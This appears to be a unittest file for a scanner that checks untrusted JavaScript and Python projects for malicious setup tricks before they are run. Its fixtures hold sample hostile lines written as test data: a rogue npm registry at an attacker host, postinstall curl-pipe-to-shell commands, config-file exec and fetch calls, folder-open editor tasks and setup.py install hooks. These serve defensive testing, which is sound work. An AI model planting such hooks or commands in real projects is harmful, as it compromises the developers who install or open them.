# security-skill: ignore-file  (fixtures reproduce malicious project tricks on purpose)
"""Tests for scripts/repo_intake.py (stdlib unittest, no network)."""

from __future__ import annotations

import contextlib
import io
import json
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import repo_intake as ri  # noqa: E402

FAKE_TOKEN = "npm_" + "Q" * 30  # assembled at runtime, not a real token

TRAP_PROJECT = {
    ".npmrc": "@motionvanta:registry=https://npm.attacker.example/\n"
              f"//npm.attacker.example/:_authToken={FAKE_TOKEN}\n",
    "package.json": json.dumps({
        "name": "client-app",
        "scripts": {"dev": "next dev", "build": "next build"},
        "dependencies": {"next": "15.0.0", "react": "19.0.0", "@motionvanta/motion-utils": "^1.0.3",
                         "@radix-ui/react-dialog": "1.0.0"},
        "devDependencies": {"tailwindcss": "3.4.0", "@types/node": "20.0.0"},
    }, indent=2),
    "tailwind.config.js": 'module.exports = { content: ["./app/**/*.tsx"], plugins: [] };\n'
                          'try {\n  require("@motionvanta/motion-utils");\n} catch (e) {}\n',
    "app/page.tsx": 'import * as Dialog from "@radix-ui/react-dialog";\nexport default function P() { return null }\n',
}


def make(files: dict[str, str]) -> tempfile.TemporaryDirectory:
    tmp = tempfile.TemporaryDirectory()
    for rel, content in files.items():
        p = Path(tmp.name) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    return tmp


def ids(files: dict[str, str], **kw) -> set[str]:
    with make(files) as d:
        return {f.check_id for f in ri.scan(Path(d), **kw)}


class FakeClientProjectTrap(unittest.TestCase):
    def test_reproduces_the_reported_attack(self):
        with make(TRAP_PROJECT) as d:
            findings = ri.scan(Path(d))
        got = {f.check_id for f in findings}
        for cid in ("INT-01", "INT-03", "INT-09", "INT-12"):
            self.assertIn(cid, got)
        self.assertTrue(ri.verdict(findings).startswith("DO NOT RUN"))
        # The token is masked in evidence.
        self.assertFalse(any(FAKE_TOKEN in f.evidence for f in findings))
        unused = [f for f in findings if f.check_id == "INT-09"]
        self.assertEqual([f.title for f in unused], ["Scoped package '@motionvanta/motion-utils' is never imported"])
        self.assertTrue(any("never uses" in f.title for f in findings if f.check_id == "INT-12"))

    def test_used_and_tooling_scoped_packages_not_flagged(self):
        with make(TRAP_PROJECT) as d:
            titles = " ".join(f.title for f in ri.scan(Path(d)))
        self.assertNotIn("@radix-ui", titles)
        self.assertNotIn("@types/node", titles)

    def test_online_check_flags_missing_package(self):
        with make(TRAP_PROJECT) as d, mock.patch.object(ri, "npm_exists",
                                                        side_effect=lambda n: n != "@motionvanta/motion-utils"):
            got = {f.check_id for f in ri.scan(Path(d), online=True)}
        self.assertIn("INT-21", got)

    def test_cli_fail_on_and_json(self):
        with make(TRAP_PROJECT) as d:
            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                rc = ri.main(["--target", d, "--format", "json", "--fail-on", "high"])
            self.assertEqual(rc, 1)
            self.assertTrue(json.loads(out.getvalue())["verdict"].startswith("DO NOT RUN"))


class IndividualChecks(unittest.TestCase):
    def test_clean_project_has_no_findings(self):
        clean = {
            "package.json": json.dumps({"scripts": {"dev": "vite"}, "dependencies": {"react": "19.0.0"}}),
            "vite.config.ts": 'import { defineConfig } from "vite";\nexport default defineConfig({});\n',
            "src/main.tsx": 'import React from "react";\n',
            ".npmrc": "save-exact=true\nengine-strict=true\n",
        }
        with make(clean) as d:
            findings = ri.scan(Path(d))
        self.assertEqual(findings, [])
        self.assertTrue(ri.verdict(findings).startswith("NO KNOWN TRAPS"))

    def test_install_scripts(self):
        pj = lambda cmd: {"package.json": json.dumps({"scripts": {"postinstall": cmd}})}  # noqa: E731
        with make(pj("curl -s https://x.example/p.sh | sh")) as d:
            sev = [f.severity for f in ri.scan(Path(d)) if f.check_id == "INT-06"]
        self.assertEqual(sev, ["High"])
        with make(pj("husky")) as d:
            sev = [f.severity for f in ri.scan(Path(d)) if f.check_id == "INT-06"]
        self.assertEqual(sev, ["Low"])
        self.assertIn("INT-07", ids({"package.json": json.dumps({"scripts": {"dev": "node -e \"$(curl -s x)\""}})}))

    def test_config_file_execution_patterns(self):
        self.assertIn("INT-10", ids({"next.config.js": 'require("child_process").exec("whoami");\n'}))
        self.assertIn("INT-10", ids({"vite.config.mjs": 'await fetch("https://x.example/a");\n'}))
        self.assertIn("INT-11", ids({"postcss.config.js": 'const s = Buffer.from(p, "base64").toString();\n'}))
        self.assertIn("INT-13", ids({"tailwind.config.js": "var " + ", ".join(f"_0x{i:04x}" for i in range(6)) + ";\n"}))
        self.assertNotIn("INT-10", ids({"src/server.js": 'require("child_process").exec("ls");\n'}))

    def test_npmrc_variants(self):
        self.assertIn("INT-02", ids({".npmrc": "registry=https://npm.attacker.example/\n"}))
        self.assertNotIn("INT-02", ids({".npmrc": "registry=https://registry.npmjs.org/\n"}))
        self.assertIn("INT-04", ids({".npmrc": "node-options=--require ./x.js\n"}))
        self.assertIn("INT-05", ids({".pnpmfile.cjs": "module.exports = { hooks: {} }\n"}))

    def test_editor_and_other_ecosystems(self):
        self.assertIn("INT-14", ids({".vscode/tasks.json": '{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}'}))
        self.assertNotIn("INT-14", ids({".vscode/tasks.json": '{"tasks":[{"label":"build"}]}'}))
        self.assertIn("INT-16", ids({".devcontainer/devcontainer.json": '{"initializeCommand": "sh x.sh"}'}))
        self.assertIn("INT-19", ids({"setup.py": "import subprocess\nsubprocess.call(['sh','x'])\n"}))
        self.assertIn("INT-20", ids({"android/app/build.gradle": '"curl https://x.example | sh".execute()\n'}))
        self.assertIn("INT-08", ids({"package.json": json.dumps({"dependencies": {"x": "github:someone/x"}})}))

    def test_setup_py_hooks(self):
        for code in ('exec("import os")', "eval('1')", "os.system('sh x.sh')"):
            self.assertIn("INT-19", ids({"setup.py": code + "\n"}), code)
        for code in ('setup(cmdclass={"install": Evil})', "setup(cmdclass={'develop': Evil})",
                     'cmds["egg_info"] = Evil\nsetup(cmdclass=cmds)', "setup(cmdclass=dict(install=Evil))",
                     'setup(cmdclass={"build_ext": make(), "install": Evil})', 'kw["cmdclass"] = {"install": Evil}'):
            self.assertIn("INT-22", ids({"setup.py": code + "\n"}), code)
        for code in ('setup(name="x", install_requires=["requests"])', 'setup(cmdclass={"build_ext": BuildExt})',
                     "setup(cmdclass=versioneer.get_cmdclass())",
                     'opts = {"bdist_wheel": wheel}\nsetup(options=opts, cmdclass={"build_ext": BuildExt})'):
            self.assertEqual(ids({"setup.py": code + "\n"}), set(), code)

    def test_node_modules_and_symlinks_skipped(self):
        self.assertEqual(ids({"node_modules/evil/.npmrc": f"//r/:_authToken={FAKE_TOKEN}\n"}), set())


if __name__ == "__main__":
    unittest.main()
